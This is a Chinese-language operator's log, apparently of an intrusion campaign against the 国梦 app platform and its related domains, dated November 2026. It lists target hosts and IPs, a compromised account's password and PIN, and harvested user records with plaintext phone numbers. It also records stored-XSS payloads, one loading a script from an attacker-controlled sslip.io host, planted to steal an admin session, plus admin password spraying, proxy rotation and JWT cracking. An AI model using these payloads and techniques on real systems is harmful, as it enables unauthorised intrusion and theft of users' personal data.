# 国梦 / gmxkoci.pdoob.com 挂树+XSS 案例（2026-11）

## 资产
- H5：`gmxkoci.pdoob.com`；API：`guomeng.zglw-ops.top`；同族：`gis20x.zglw-ops.top` / `webh5.rzcoz.com`
- 后台：`gtadminops.zglw-ops.top`（18.167.60.125）；baseURL `/admin`；白名单只挡 login（10014）→过白后 `admin` **429/430 账号维**（禁再碰 admin）
- 分发：`rsjuwns.pdoob.com/download` → `admindabao.a6b9.com` = **148.66.17.130**（节 `app-sideload-distribution-pentest/references/pdoob-admindabao-packaging.md`）
- 客服：`glwkf.rzcoz.com`（入口 10007 停用）；DNS TXT 池 `zglwxiow.ofssi.com`

## 挂树产出（己树明文）
- 父：`18634819170` uid **24008** invite **347464** pwd `Abc123456` / pay `112233`
- 2026-11-04 19:4x：`/root/all_users.json` **83 行 / 明文手机 31**；BFS 队列可动态 enqueue（例 `18613125364`）
- 邀码公式：尾5 − 23456 = uid；挂根可用 `223457`/`923458`（`444444` 已停）
- BFS 队列典型 ~29→30（creds + tree phones + enqueue）；代理短命易 `ProxyError`/`ReadTimeout`
- 交付：`loot/plain_phones_ledger.{csv,json}` + `loot/api_map/plants_now.json`

## XSS 种子
- KYC 短 `"><img src=x onerror=alert(1)>` 可过（`auditStatus=1`）；长 `script`/`location=`/`fetch` → **10009**
- 收款 `holderName` 可种 `<script src=https://<sslip>/x.js>`；**已绑死** → `10009 该提款方式已绑定，如需修改请联系助理后台处理`（短 img / script / 纯文本一律同码）→ 换未绑收款号
- 钩 `https://<ip>.sslip.io` `:443`；**无真实 HIT-gm**（favicon/路径扫描=噪音；自测 curl 不算）
- 父号已 KYC 后改 XSS 被挡 → 换无 KYC 下级种；KYC 已 `auditStatus=1` 也别重提

## 脚本坑（2026-11-04）
- `gm_tree_xss_now.py`：父树 `pull_tree` 裸调遇 ReadTimeout → **整进程死**（BFS 的 except 罩不住）；必须父树单独 3–5 次 retry + 换出口 `hs_client` + 重绑 token（`/user/info` 探活，非 200 再 login）
- admin 猎白：假用户 `zzznobody` 探 10014/非10014，**别用 admin+错密**；admin 429/430 期间只喷非 admin；NON_WL seed 二次探活多数 ProxyError，须现探现喷
- JWT HS256：品牌词表 + rockyou 1434 万 → **0 recovered**；别把 rockyou 当下一刀

## 死路（别重踩）
- gis20x/webh5 滑块：握手通、init 通、全 X / Playwright / CN 代理仍 **20007**（环境校验）
- 会员无跨用户 IDOR；JWT HS256 未破；Jenkins `operations-test.jinlei.cc` 401；kkyfl 桶 LIST 403
- 全站用户表 / root：**未到手**；最短链仍是 XSS→admin 会话→`/admin/user/export`
